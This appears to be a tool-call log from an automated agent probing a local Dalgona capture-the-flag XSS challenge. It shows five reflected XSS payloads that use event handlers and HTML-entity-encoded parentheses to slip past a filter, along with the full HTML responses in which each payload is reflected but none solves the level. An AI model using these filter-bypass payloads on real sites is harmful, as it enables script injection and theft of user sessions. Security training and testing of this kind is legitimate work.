# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: xss_bypass_no_lt_paren_v2
- **Call ID**: 3ENvt4oluNCkQ0n2b3vUGXqGCmI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32808
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onmouseover%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22
    /page?name=%22%20onerror%3Dwindow.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
    /page?name=%22%20onerror%3Dtop.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 938 bytes
[info] [5/5] /page?name=%22%20onerror%3Dtop.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 942 bytes
[info] [4/5] /page?name=%22%20onerror%3Dwindow.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 945 bytes
[info] [2/5] /page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 -> Status: 200, Size: 938 bytes
[info] [3/5] /page?name=%22%20onmouseover%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22 -> Status: 200, Size: 934 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-791217095.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 938 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:53 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=alert&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%22%20onerror%3Dtop.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 942 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:53 GMT
Content-Length: 942


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=top.alert&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%22%20onerror%3Dwindow.alert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 945 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:53 GMT
Content-Length: 945


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onerror=window.alert&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%22%20onmouseover%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20x%3D%22
Status: 200
Size: 934 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:53 GMT
Content-Length: 934


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onmouseover=alert&#40;'XSS'&#41; x="">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22
Status: 200
Size: 938 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:20:53 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onfocus=alert&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%22%20onerror%3Dalert%26%2340%3B%2...   200      938       
[info] 5      /page?name=%22%20onerror%3Dtop.alert%26%2340%...   200      942       
[info] 4      /page?name=%22%20onerror%3Dwindow.alert%26%23...   200      945       
[info] 3      /page?name=%22%20onmouseover%3Dalert%26%2340%...   200      934       
[info] 2      /page?name=%22%20onfocus%3Dalert%26%2340%3B%2...   200      938       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
